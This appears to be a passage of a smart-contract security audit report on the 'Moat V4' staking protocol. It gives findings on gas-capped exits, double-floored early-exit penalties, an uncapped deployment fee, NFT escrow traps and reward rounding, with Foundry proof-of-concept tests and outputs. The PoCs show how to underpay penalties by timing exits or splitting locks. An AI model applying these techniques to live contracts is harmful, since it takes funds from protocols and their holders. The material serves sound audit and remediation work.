import "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";

/// Shared helpers for the test/audit fork suite: Moat lifecycles against REAL deployed tokens.
///
/// Every test is skipped unless NINTH_PASS_FORK=true, so the offline suite never touches the network:
///   NINTH_PASS_FORK=true forge test --match-path test/audit/<file> -vv
/// Each file pins a block. Public (non-archive) RPCs keep only recent state (BSC/ETH/AVAX: minutes to hours),
/// so a later rerun needs either Foundry's RPC cache (~/.foundry/cache/rpc, filled by the first run) or an
/// archive RPC passed through the file's NINTH_PASS_<CHAIN>_RPC variable, or NINTH_PASS_FORK_BLOCK=<recent block> to fork
/// a recent block instead (one chain file per run).
abstract contract NinthPassForkBase is Test {
    uint256 internal constant HELICON_BLOCK = 10_000_000; // C-Chain / Blaze L1 / The Grotto at the default rate
    uint256 internal constant ETH_TX_CAP = 16_777_216; // EIP-7825 per-transaction cap (Fusaka)

    address internal safe = makeAddr("a16.platformSafe");
    address internal feeRecipient = makeAddr("a16.feeRecipient");
    address internal project = makeAddr("a16.project");
    ProtocolDeploy.Protocol internal p;

    /// False (and the test skipped) unless NINTH_PASS_FORK=true. Otherwise forks `rpcEnv` (default `rpcDefault`) at
    /// `blockNo` and deploys the shared contracts exactly as the deploy script does.
    function _forkAndDeploy(string memory rpcEnv, string memory rpcDefault, uint256 blockNo) internal returns (bool) {
        if (!vm.envOr("NINTH_PASS_FORK", false)) {
            vm.skip(true);
            return false;
        }
        vm.createSelectFork(vm.envOr(rpcEnv, rpcDefault), vm.envOr("NINTH_PASS_FORK_BLOCK", blockNo));
        p = ProtocolDeploy.deploy(safe, feeRecipient);
        return true;
    }

    /// A Moat through the factory, the project as primary admin (as in test/fork/ForkSmoke.t.sol).
    function _deployMoat(address stakingToken, address[] memory rewards) internal returns (MoatV4 m) {
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = stakingToken;
        prm.rewardTokens = rewards;
        vm.prank(project);
        m = MoatV4(p.factory.deployMoat(prm).moat);
    }

    function _one(address a) internal pure returns (address[] memory r) {
        r = new address[](1);
        r[0] = a;
    }

    function _ids(uint256 id) internal pure returns (uint256[] memory r) {
        r = new uint256[](1);
        r[0] = id;
    }

    /// Next block(s) and some seconds later.
    function _next(uint256 blocks, uint256 secs) internal {
        vm.roll(block.number + blocks);
        vm.warp(block.timestamp + secs);
    }

    /// Revert data -> readable reason (Error(string) decoded; anything else as hex).
    function _reason(bytes memory err) internal pure returns (string memory) {
        if (err.length >= 68 && bytes4(err) == 0x08c379a0) {
            bytes memory s = new bytes(err.length - 4);
            for (uint256 i = 4; i < err.length; ++i) {
                s[i - 4] = err[i];
            }
            return abi.decode(s, (string));
        }
        return vm.toString(err);
    }
}
```

Output (offline):

```text
[PASS] test_M06_Baseline_NotWhitelisted_CreateAndExitCostTheSame()
Logs:
  not whitelisted: lock(150 units) gas    : 13799569
  not whitelisted: exitLock(150 units) gas: 13629784

[PASS] test_M06_EarlyExitFitsOnlyWhileThePenaltyIsHigh()
Logs:
  early exit after (hours)         : 1
    holder would receive (units)  : 15.342900000000000000
    gas needed                     : 16064472
    fits Ethereum's cap (1 = yes)  : 1
  early exit after (hours)         : 96
    holder would receive (units)  : 52.744950000000000000
    gas needed                     : 16692329
    fits Ethereum's cap (1 = yes)  : 1
  early exit after (hours)         : 120
    holder would receive (units)  : 62.207400000000000000
    gas needed                     : 16900832
    fits Ethereum's cap (1 = yes)  : 0
  early exit after (hours)         : 360
    holder would receive (units)  : 156.712500000000000000
    gas needed                     : 18429855
    fits Ethereum's cap (1 = yes)  : 0
  early exit after (hours)         : 696
    holder would receive (units)  : 289.067400000000000000
    gas needed                     : 20795859
    fits Ethereum's cap (1 = yes)  : 0

[PASS] test_M06_FrozenWindow()
Logs:
  lock gas per unit (whitelisted Moat)    : 19279
  exit gas per unit (whitelisted Moat)    : 69501
  Ethereum: largest lock that can exit    : 239
  Ethereum: largest lock that can be made : 848
  Helicon:  largest lock that can exit    : 141
  Helicon:  largest lock that can be made : 496

[PASS] test_M06_NoWayOut_SaleOrUnWhitelisting()

[PASS] test_M06_OnlyTheTokenOwnerCanRescue_ByWhitelistingTheHolder()

[PASS] test_M06_StakedTokensLeaveInParts()

[PASS] test_M06_WhitelistedMoat_LockCanBeCreatedButNeverExited()
Logs:
  lock(300 units) gas                            : 6421191
  exitLock(300 units) gas needed                 : 20929010
  exitLock within Ethereum's 16,777,216 (1 = yes): 0
  exitLock within a 10M Helicon block (1 = yes)  : 0

[PASS] test_M06_WhyTheMoatGetsWhitelisted()
Logs:
  deposit gas per unit, Moat not whitelisted: 89861
  deposit gas per unit, Moat whitelisted    : 20360
  largest deposit, not whitelisted, Ethereum: 184
  largest deposit, not whitelisted, Helicon : 109
```

Output (real Pandora on an Ethereum fork, block 26,478,306):

```text
[PASS] test_M06_Fork_RealPandora_WhitelistedMoatLockCannotExit()
Logs:
  PANDORA owner                                  : 0x508894ABC5905eBE8c5B6D6EcaA0Fe24Bb63aB0b
  holder balance (units)                         : 587.454445515953224295
  real PANDORA: lock(300 units) gas              : 6423279
  real PANDORA: exitLock(300 units) gas needed   : 20923289
  exitLock within Ethereum's 16,777,216 (1 = yes): 0
```

## Recommendation

Let holders withdraw matured lock principal in smaller amounts. Deduct each payout from the remaining balance and close the lock only when the balance reaches zero. Allow partial payouts for emergency withdrawals and failed-return claims as well.

## Team Response

Fixed.

# [M-03] Double Flooring Undercharges Early Exits: Timed Exits Skip Nearly 1 bp of Principal, Split Locks Skip One Unit Each (R-14 Fixed Only the Fee)

## Severity

Medium Risk

**Impact: Low.** Every early exit pays less penalty than the documented formula: half a basis point of the principal
on average, and up to 1 basis point when the exit second is chosen (99.97 tokens on a 1,000,000-token lock, 24.99 of
them the protocol's share). Splitting a position into many locks skips up to one more unit per lock. The burn and the
protocol fees bear it.

**Likelihood: High.** No setup and no special state: every early exit by any holder is charged short, and the best
exit second is a computed timestamp (each basis-point step lasts about 3,300 seconds on a 365-day lock).

## Description

The README defines the early-exit penalty as falling "linearly from 95% at the start of the lock to 0 at its end", and
`docs/AUDIT.md` gives the formula "Penalty = 95% x time left / lock length". `previewEarlyExit()`, which `earlyExitLock()`
uses, computes it in two floored steps:

1. `penaltyBps = ⌊9,500 × (end − now) / (end − start)⌋` turns the linear penalty into a staircase of whole basis
   points. Between two steps the exact penalty keeps falling, but the charged one stays at the lower step, so the
   exit right after a step pays almost 1 bp of the principal less than documented.
2. `penalty = ⌊amount × penaltyBps / 10,000⌋` floors again to whole units, so each lock pays up to one unit less.
   Splitting a position into many locks multiplies that unit.

Both steps round in the exiter's favour. R-14 found the same pattern in the exit fee ("so exits under 200 base units
paid nothing; with low-decimal tokens an exit split into such pieces skipped the fee") and made the fee round up. The
penalty is computed in the same function, from the same exit, and still rounds down. 75% of the penalty is burned and
25% accrues to the protocol (R-26), so both lose what the rounding skips.

## Location of Affected Code

`previewEarlyExit()` floors the penalty twice, both times in the exiter's favour; only the fee rounds up:

File: [src/MoatV4.sol#L470-L478](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L470-L478)

```solidity
function previewEarlyExit(uint256 id) public view returns (uint256 burnPart, uint256 protocolPart, uint256 fee) {
    Position storage p = positions[id];
    if (block.timestamp >= p.end) return (0, 0, 0);
    uint256 penaltyBps = (EARLY_EXIT_MAX_BPS * (p.end - block.timestamp)) / (p.end - p.start);
    uint256 penalty = (p.amount * penaltyBps) / BPS;
    burnPart = (penalty * PENALTY_BURN_BPS) / BPS;
    protocolPart = penalty - burnPart;
    fee = _fee(p.amount - penalty);
}
```

`earlyExitLock()` charges exactly this preview:

File: [src/MoatV4.sol#L291](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L291)

```solidity
(uint256 burnPart, uint256 protocolPart, uint256 fee) = previewEarlyExit(id);
```

## Impact

- **Every early exit is charged short.** Of 1,000 exit seconds spread over a 1,000,000-token, 365-day lock, all 1,000
  pay less than documented, by 49.997 tokens (half a basis point) on average. No holder has to do anything for it.
- **Timed exits skip almost 1 bp of the principal.** On a 1,000,000-token, 365-day lock, the exit second right after
  a basis-point step pays 99.97 tokens less penalty than documented. On a step the two agree (0.003 tokens apart).
- **The protocol's share is charged short.** At that second the protocol receives 119,325.00 tokens instead of the
  documented 119,349.99; the burn receives 74.98 tokens less.
- **Splitting skips a unit per lock.** 100 locks of 1,141 units pay 54,100 units of penalty where one lock of 114,100
  units pays 54,197, and return 59,700 units instead of 59,603. Positions store raw amounts, so with a 0-decimal
  staking token these are 97 whole tokens; each extra lock costs about 321,000 gas.
- Principal of other holders is not affected.

## Proof of Concept

Complete PoC file: `test/findings/M03_EarlyExitPenaltyRoundsDownTwice.t.sol`. Production route: the shared contracts
come from `ProtocolDeploy`, the Moat from `MoatFactoryV4.deployMoat()`.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [M-03] The documented early-exit penalty is 95% x time left / lock length. `previewEarlyExit` floors it to whole
/// basis points first and then to whole units, so it always rounds in the exiter's favour. An exit timed to the second
/// after a basis-point step skips almost 1 bp of the principal (99.97 tokens on a 1,000,000-token lock), and splitting
/// a position into many locks skips up to 1 unit per lock. R-14 made the 0.5% fee round up for exactly this reason;
/// the penalty, taken in the same exit, still rounds down. Production route: ProtocolDeploy + factory.deployMoat.
contract M03_EarlyExitPenaltyRoundsDownTwiceTest is Test {
    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MoatV4 m;
    MoatV4Admin x;

    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet");
    address alice = makeAddr("alice");

    function setUp() public {
        vm.warp(1_000 days + 3 hours);
        p = ProtocolDeploy.deploy(safe, safe);
        token = new MockERC20("Project", "PRJ", 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        vm.prank(project);
        MoatFactoryV4.Deployment memory d = p.factory.deployMoat(prm);
        m = MoatV4(d.moat);
        x = MoatV4Admin(d.moat);
        token.mint(alice, 10_000_000e18);
        vm.prank(alice);
        token.approve(address(m), type(uint256).max);
    }

    /// The documented penalty, exact (rounded down only once, at the end).
    function _exactPenalty(uint256 id) internal view returns (uint256) {
        (uint64 start, uint64 end,, uint256 amount,) = m.positions(id);
        return (amount * 9_500 * (end - block.timestamp)) / (10_000 * uint256(end - start));
    }

    function _penalty(uint256 id) internal view returns (uint256) {
        (uint256 burnPart, uint256 protocolPart,) = m.previewEarlyExit(id);
        return burnPart + protocolPart;
    }

    /// 1. One 1,000,000-token, 365-day lock. Scanning one basis-point step (~3,300 s) around mid-lock, the exit second
    ///    right after a step pays 99.97 tokens less penalty than documented; the protocol's 25% share of it is lost too.
    ///    Control: at the second on a step, the two agree.
    function test_1_ExitTimedToABasisPointStep() public {
        vm.prank(alice);
        uint256 id = m.lock(1_000_000e18, 365 days);
        vm.warp(block.timestamp + 182 days);
        uint256 t0 = block.timestamp;
        (uint256 bestGap, uint256 bestT, uint256 minGap) = (0, 0, type(uint256).max);
        for (uint256 s; s < 3_400; ++s) {
            vm.warp(t0 + s);
            uint256 gap = _exactPenalty(id) - _penalty(id);
            if (gap > bestGap) (bestGap, bestT) = (gap, t0 + s);
            if (gap < minGap) minGap = gap;
        }
        emit log_named_decimal_uint("penalty skipped at the best second (tokens)", bestGap, 18);
        emit log_named_decimal_uint("penalty skipped at a step second (tokens)", minGap, 18);
        assertGt(bestGap, 99.9e18, "almost 1 bp of the principal");
        assertLt(minGap, 1e18, "control: on a step the penalty matches");

        vm.warp(bestT);
        uint256 exact = _exactPenalty(id);
        (, uint256 protocolPart,) = m.previewEarlyExit(id);
        uint256 b0 = token.balanceOf(alice);
        vm.prank(alice);
        m.earlyExitLock(id);
        emit log_named_decimal_uint("alice receives (tokens)", token.balanceOf(alice) - b0, 18);
        emit log_named_decimal_uint("protocol share, documented (tokens)", exact - (exact * 7_500) / 10_000, 18);
        emit log_named_decimal_uint("protocol share, charged (tokens)", protocolPart, 18);
    }

    /// 2. The same position as 100 locks of 1,141 units each (or one lock of 114,100 units), exited at the same second:
    ///    the pieces pay 97 units less penalty in total. With a low-decimal token those units are whole tokens.
    function test_2_SplittingIntoPiecesSkipsAUnitEach() public {
        uint256 piece = 1_141;
        vm.startPrank(alice);
        uint256 single = m.lock(piece * 100, 365 days);
        uint256[] memory ids = new uint256[](100);
        for (uint256 i; i < 100; ++i) {
            ids[i] = m.lock(piece, 365 days);
        }
        vm.stopPrank();
        (uint64 start, uint64 end,,,) = m.positions(single);
        // the second at which the penalty is 47.5% (half of 95%)
        vm.warp(start + (uint256(end) - start) / 2);
        uint256 pieces;
        for (uint256 i; i < 100; ++i) {
            pieces += _penalty(ids[i]);
        }
        uint256 one = _penalty(single);
        emit log_named_uint("penalty, one lock (units)", one);
        emit log_named_uint("penalty, 100 pieces (units)", pieces);
        assertEq(one - pieces, 97);

        uint256 b0 = token.balanceOf(alice);
        vm.prank(alice);
        m.earlyExitLock(single);
        uint256 gotOne = token.balanceOf(alice) - b0;
        b0 = token.balanceOf(alice);
        vm.startPrank(alice);
        for (uint256 i; i < 100; ++i) {
            m.earlyExitLock(ids[i]);
        }
        vm.stopPrank();
        uint256 gotPieces = token.balanceOf(alice) - b0;
        emit log_named_uint("returned, one lock (units)", gotOne);
        emit log_named_uint("returned, 100 pieces (units)", gotPieces);
        assertGt(gotPieces, gotOne);
    }

    /// 3. Control: the 0.5% fee rounds up (R-14), so splitting can never skip it.
    function test_3_Control_FeeRoundsUp() public {
        vm.prank(alice);
        uint256 id = m.lock(1, 1 days);
        vm.warp(block.timestamp + 2 days);
        (,, uint256 fee) = m.previewEarlyExit(id);
        assertEq(fee, 0, "an ended lock has no early-exit preview");
        uint256 b0 = token.balanceOf(alice);
        vm.prank(alice);
        m.exitLock(id);
        assertEq(token.balanceOf(alice) - b0, 0, "a 1-unit exit pays its 1-unit fee");
    }

    /// 4. Untimed exits: 1,000 exit seconds spread over a 1,000,000-token, 365-day lock, none of them chosen. Every one
    ///    pays less than documented, by half a basis point of the principal (~50 tokens) on average.
    function test_4_UntimedExitsAreShortOnAverage() public {
        vm.prank(alice);
        uint256 id = m.lock(1_000_000e18, 365 days);
        (uint64 start, uint64 end,,,) = m.positions(id);
        uint256 sum;
        uint256 short;
        uint256 n = 1_000;
        for (uint256 i; i < n; ++i) {
            vm.warp(start + 1 + (i * 31_357) % (uint256(end) - start - 1)); // stride unrelated to the step length
            uint256 gap = _exactPenalty(id) - _penalty(id);
            sum += gap;
            if (gap > 0) ++short;
        }
        emit log_named_uint("exits charged short (of 1,000)", short);
        emit log_named_decimal_uint("average penalty skipped (tokens)", sum / n, 18);
        assertEq(short, n, "every exit is charged short");
        assertGt(sum / n, 45e18);
        assertLt(sum / n, 55e18);
    }

    /// 5. The same split as case 2 with a 0-decimal staking token (decimals 0 to 18 are supported): positions store raw
    ///    amounts, so the 97 skipped units are 97 whole tokens. Also logs the gas each extra lock costs.
    function test_5_ZeroDecimalTokenSplitSkipsWholeTokens() public {
        MockERC20 t0 = new MockERC20("Whole", "WHL", 0);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(t0);
        vm.prank(project);
        MoatV4 m0 = MoatV4(p.factory.deployMoat(prm).moat);
        t0.mint(alice, 1_000_000);
        uint256 piece = 1_141; // whole tokens
        vm.startPrank(alice);
        t0.approve(address(m0), type(uint256).max);
        uint256 single = m0.lock(piece * 100, 365 days);
        uint256[] memory ids = new uint256[](100);
        uint256 g = gasleft();
        for (uint256 i; i < 100; ++i) {
            ids[i] = m0.lock(piece, 365 days);
        }
        uint256 gasLocks = g - gasleft();
        vm.stopPrank();
        (uint64 start, uint64 end,,,) = m0.positions(single);
        vm.warp(start + (uint256(end) - start) / 2);

        uint256 b0 = t0.balanceOf(alice);
        vm.prank(alice);
        m0.earlyExitLock(single);
        uint256 gotOne = t0.balanceOf(alice) - b0;
        b0 = t0.balanceOf(alice);
        vm.startPrank(alice);
        g = gasleft();
        for (uint256 i; i < 100; ++i) {
            m0.earlyExitLock(ids[i]);
        }
        uint256 gasExits = g - gasleft();
        vm.stopPrank();
        uint256 gotPieces = t0.balanceOf(alice) - b0;
        emit log_named_uint("returned, one lock (whole tokens)", gotOne);
        emit log_named_uint("returned, 100 pieces (whole tokens)", gotPieces);
        emit log_named_uint("gas per extra lock (lock + early exit)", (gasLocks + gasExits) / 100);
        assertEq(gotPieces - gotOne, 97, "97 whole tokens of penalty skipped");
    }
}
```

Run:

```sh
forge test --match-path test/findings/M03_EarlyExitPenaltyRoundsDownTwice.t.sol -vv
```

Result (5/5 pass on both the `shanghai` and `paris` builds):

```
[PASS] test_1_ExitTimedToABasisPointStep()
  penalty skipped at the best second (tokens): 99.973427475989826519
  penalty skipped at a step second (tokens): 0.003479735287046527
  alice receives (tokens): 520086.500000000000000000
  protocol share, documented (tokens): 119349.993356868997456630
  protocol share, charged (tokens): 119325.000000000000000000
[PASS] test_2_SplittingIntoPiecesSkipsAUnitEach()
  penalty, one lock (units): 54197
  penalty, 100 pieces (units): 54100
  returned, one lock (units): 59603
  returned, 100 pieces (units): 59700
[PASS] test_3_Control_FeeRoundsUp()
[PASS] test_4_UntimedExitsAreShortOnAverage()
  exits charged short (of 1,000): 1000
  average penalty skipped (tokens): 49.996903668273671689
[PASS] test_5_ZeroDecimalTokenSplitSkipsWholeTokens()
  returned, one lock (whole tokens): 59603
  returned, 100 pieces (whole tokens): 59700
  gas per extra lock (lock + early exit): 321387
Suite result: ok. 5 passed; 0 failed; 0 skipped
```

| Test                                             | Setup                                                                                       | Result                                                                                                                                            |
| ------------------------------------------------ | ------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------- |
| `test_1_ExitTimedToABasisPointStep()`            | 1,000,000-token, 365-day lock; every second of one basis-point step around mid-lock scanned | best second: 99.97 tokens of penalty skipped; on a step: 0.003. The exit at the best second charges the protocol 119,325.00 instead of 119,349.99 |
| `test_2_SplittingIntoPiecesSkipsAUnitEach()`     | one lock of 114,100 units vs 100 locks of 1,141, exited at the 47.5% second                 | penalty 54,197 vs 54,100; returned 59,603 vs 59,700                                                                                               |
| `test_3_Control_FeeRoundsUp()`                   | a 1-unit lock exited after its end                                                          | the rounded-up fee takes the whole unit (R-14)                                                                                                    |
| `test_4_UntimedExitsAreShortOnAverage()`         | 1,000,000-token, 365-day lock; 1,000 exit seconds spread over the lock, none chosen         | all 1,000 are charged short; 49.997 tokens (0.5 bp) skipped on average                                                                            |
| `test_5_ZeroDecimalTokenSplitSkipsWholeTokens()` | case 2 with a 0-decimal staking token                                                       | the pieces return 97 whole tokens more; each extra lock costs 321,387 gas                                                                         |

## Recommendation

Compute the penalty in one step and round it up, as R-14 does for the fee:

```diff
 // src/MoatV4.sol, previewEarlyExit
-        uint256 penaltyBps = (EARLY_EXIT_MAX_BPS * (p.end - block.timestamp)) / (p.end - p.start);
-        uint256 penalty = (p.amount * penaltyBps) / BPS;
+        // One step, rounded up (like the fee, R-14): never below the documented 95% x time left / length.
+        uint256 penalty = Math.mulDiv(
+            p.amount, EARLY_EXIT_MAX_BPS * (p.end - block.timestamp), BPS * (p.end - p.start), Math.Rounding.Ceil
+        );
```

With one rounding, upward, the charged penalty is never below the documented formula, and splitting cannot lower it
(the sum of rounded-up pieces is at least the rounded-up whole). Waiting still never costs more, because the penalty
keeps falling towards the end of the lock. With the fix, cases 1, 2, 4 and 5 fail as intended: the charged penalty is at or
above the exact one at every second, so the PoC's `exact − charged` underflows. The core grows by 152 bytes. No test
in the team's suite fails.

## Team Response

Fixed.

# [L-01] `deployMoat()` Has No Caller-Side Limit on the Deployment Fee

## Severity

Low Risk

## Description

Anyone can call `MoatFactoryV4.deployMoat()`. It charges the `deploymentFee` in `paymentToken` that is set at the moment the transaction executes.

The owner can change the token, the amount and the receiver at any time with `setDeploymentFee()`, with no delay. The caller has no way to state the fee they expect to pay, so a fee change that executes before a pending deployment applies to it.

## Location of Affected Code

File: [src/factory/MoatFactoryV4.sol#L109-L126](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L109-L126)

```solidity
/// Anyone (paying the deployment fee if one is set). The caller becomes the Moat's primary admin.
/// The Safe may instead name the project's wallet in `primaryAdmin`, and is the only one who may
/// set a burn-migration root.
function deployMoat(Params calldata p) external returns (Deployment memory d) {
    // code
    uint256 fee = deploymentFee;
    if (fee > 0) paymentToken.safeTransferFrom(msg.sender, feeReceiver, fee);
```

File: [src/factory/MoatFactoryV4.sol#L161-L167](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L161-L167)

```solidity
function setDeploymentFee(address token, uint256 fee, address receiver) external onlyOwner {
    if (fee > 0 && (token == address(0) || receiver == address(0))) revert ZeroAddress();
    paymentToken = IERC20(token);
    deploymentFee = fee;
    feeReceiver = receiver;
    emit DeploymentFeeSet(token, fee, receiver);
}
```

## Impact

Suppose a project approved the factory for more than the current fee, which is common with unlimited approvals. It then pays whatever fee is in force when its transaction lands, up to its allowance.

This doesn't need a malicious owner. A routine fee increase that executes before a pending deployment is enough.

## Proof of Concept

Save the file below as `test/audit/L01_DeploymentFee.t.sol` and run:

```bash
forge test --match-path test/audit/L01_DeploymentFee.t.sol -vv
```

The project sees a 100 USDC fee, approves the factory without a limit, and submits `deployMoat()`. A fee update to 5,000 USDC executes first, and the project is charged 5,000 USDC.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [L-01] deployMoat charges whatever fee is set when it executes; the caller cannot cap it.
contract L01_DeploymentFeeTest is Test {
    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MockERC20 usdc;

    address safe = makeAddr("platformSafe");
    address feeRecipient = makeAddr("feeRecipient");
    address project = makeAddr("projectDeployer");

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, feeRecipient);
        token = new MockERC20("Moat Token", "MOAT", 18);
        usdc = new MockERC20("USD Coin", "USDC", 6);
        vm.prank(safe);
        p.factory.setDeploymentFee(address(usdc), 100e6, feeRecipient); // the fee the project sees
        usdc.mint(project, 10_000e6);
        vm.prank(project);
        usdc.approve(address(p.factory), type(uint256).max); // a common unlimited approval
    }

    function test_L01_FeeRaisedBeforePendingDeploymentExecutes() public {
        // The project submits deployMoat expecting to pay 100 USDC. A routine fee update executes first.
        vm.prank(safe);
        p.factory.setDeploymentFee(address(usdc), 5_000e6, feeRecipient);

        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        vm.prank(project);
        p.factory.deployMoat(prm);

        assertEq(usdc.balanceOf(feeRecipient), 5_000e6, "charged the new fee, 50x what the project saw");
        assertEq(usdc.balanceOf(project), 5_000e6);
    }
}
```

Output:

```text
[PASS] test_L01_FeeRaisedBeforePendingDeploymentExecutes()
```

## Recommendation

Let the caller cap what they pay, either as extra arguments or as fields in `Params`:

```diff
-function deployMoat(Params calldata p) external returns (Deployment memory d) {
+function deployMoat(Params calldata p, address feeToken, uint256 maxFee) external returns (Deployment memory d) {
     // ...
     uint256 fee = deploymentFee;
-    if (fee > 0) paymentToken.safeTransferFrom(msg.sender, feeReceiver, fee);
+    if (fee > 0) {
+        if (address(paymentToken) != feeToken || fee > maxFee) revert FeeChanged();
+        paymentToken.safeTransferFrom(msg.sender, feeReceiver, fee);
+    }
```

Alternatively, delay fee increases so that pending deployments execute at the old fee.

## Team Response

Fixed.

# [L-02] NFT Boost Escrow Can Trap Vested Tokens

## Severity

Low Risk

## Description

When a holder stakes an approved NFT for a boost, `NftBoostModule` takes ownership of the NFT and records who staked it. `unstake()` returns the NFT to that holder. The module has no way to return ERC-20 tokens paid to it while it holds the NFT.

This matters for transferable vesting NFTs. Sablier Lockup v1.2 and later allow anyone to trigger a withdrawal that pays the stream’s current recipient. If a project approves a transferable stream NFT for boosts, the boost module becomes the recipient while the NFT is staked. Vested tokens paid during that time stay in the module when the holder unstakes. [Sablier release notes](https://github.com/sablier-labs/sdk/blob/main/CHANGELOG.md#3110---2026-04-22)

## Location of Affected Code

File: [src/NftBoostModule.sol](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/NftBoostModule.sol)

- `setCollection()` (L57-L63): the owner or a primary admin can approve a collection for boosts.
- `stake()` (L73-L92): staking transfers the NFT into the module (L87).

Unstaking returns the NFT to the recorded staker:

File: [src/NftBoostModule.sol#L95-L104](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/NftBoostModule.sol#L95-L104)

```solidity
function unstake(address collection, uint256 tokenId) external nonReentrant {
    Stake memory s = stakes[collection][tokenId];
    if (s.owner != msg.sender) revert NotStaker();
    delete stakes[collection][tokenId];
    uint16 total = accountBps[msg.sender] - s.bps;
    accountBps[msg.sender] = total;
    moat.setNftBoost(msg.sender, total);
    IERC721(collection).transferFrom(address(this), msg.sender, tokenId);
    emit BoostUnstaked(msg.sender, collection, tokenId, s.bps);
}
```

## Impact

A third party can cause vested tokens to be paid into the boost module, where the holder cannot recover them. When the holder unstakes, the returned NFT carries only the balance still in the stream. This requires a manager to approve a compatible vesting collection and a holder to stake an NFT from it.

## Recommendation

Approve only collections whose payouts remain accessible to the holder after escrow. Exclude vesting NFTs that pay their current owner unless the module can credit and return those payouts to the recorded staker.

## Team Response

Acknowledged.

# [L-03] Third-Party Checkpoints Can Discard Fractional Rewards

## Severity

Low Risk

## Description

A zero-value sToken transfer leaves the recipient’s balance unchanged, but the receipt token still calls `onBalanceMove()`. The hook checkpoints the recipient’s rewards even though their points did not change.

Each checkpoint rounds rewards down to whole raw token units and advances the holder’s reward debt to the current accumulator. The checkpoint credits only the rounded amount. Any discarded fraction is excluded from future calculations, so repeated third-party checkpoints can reduce the holder’s eventual payout.

## Location of Affected Code

The receipt token calls the Moat hook before updating balances:

File: [src/MoatReceiptToken.sol#L68-L69](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatReceiptToken.sol#L68-L69)

```solidity
moat.onBalanceMove(from, to, value); // checkpoint before balances change
super._update(from, to, value);
```

The hook checkpoints the recipient even when `pts` is zero:

File: [src/MoatV4.sol#L181-L186](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L181-L186)

```solidity
if (to != address(0)) {
    uint256 old = pointsOf(to);
    _checkpointWith(to, old);
    totalPoints += pts;
    _refreshAccountBoost(to, old + pts);
}
```

The checkpoint rounds down the rewards and advances the debt to the current accumulator:

File: [src/MoatBase.sol#L580-L587](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L580-L587)

```solidity
uint256 earned = Math.mulDiv(pts, acc - _accountDebt[tok][account], ACC);
_accountDebt[tok][account] = acc;
if (nftPts != 0) {
    // NFT boost debts are tracked only while the boost is non-zero (re-synced when it starts).
    earned += Math.mulDiv(nftPts, accNft - _accountNftDebt[tok][account], ACC);
    _accountNftDebt[tok][account] = accNft;
}
if (earned != 0) owed[tok][account] += earned;
```

## Impact

Each checkpoint can discard less than one raw unit per reward token for base rewards and less than one additional raw unit for an active NFT boost. Over repeated checkpoints, those fractions can add up to whole units the holder would otherwise receive. The impact depends on how much a raw reward unit is worth.

## Recommendation

Carry forward fractional rewards per holder and token, and include the remainder in both previews and settlements. Skip reward checkpoints for transfers that leave balances unchanged while preserving standard ERC-20 transfer behavior.

## Team Response

Fixed.

# [L-04] Full-Balance Claims Can Strand Earned Rewards

## Severity

Low Risk

## Description

The Moat combines account rewards and settled lock rewards into one `owed` balance per holder and reward token. `claim()` always checkpoints the holder’s account, settles any selected locks, and then attempts to transfer the entire balance for each selected reward token.

If a reward token limits how much can be sent in one transfer, a holder’s accrued balance can grow above that limit. Selecting fewer locks only limits which new lock rewards are added. The claim still attempts to pay the full balance already credited to the holder.

## Location of Affected Code

Account rewards are added to the holder's existing balance:

File: [src/MoatBase.sol#L587](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L587)

```solidity
if (earned != 0) owed[tok][account] += earned;
```

Lock rewards use the same balance:

File: [src/MoatBase.sol#L687-L688](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L687-L688)

```solidity
uint256 earned = _positionEarned(tok, id, g, a);
if (earned != 0) owed[tok][holder] += earned;
```

`claim()` uses the entire `owed` balance as the transfer amount:

File: [src/MoatV4.sol#L320-L331](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L320-L331)

```solidity
_checkpointAccount(msg.sender);

address to = recipientOf(msg.sender);
for (uint256 i; i < tokens.length; ++i) {
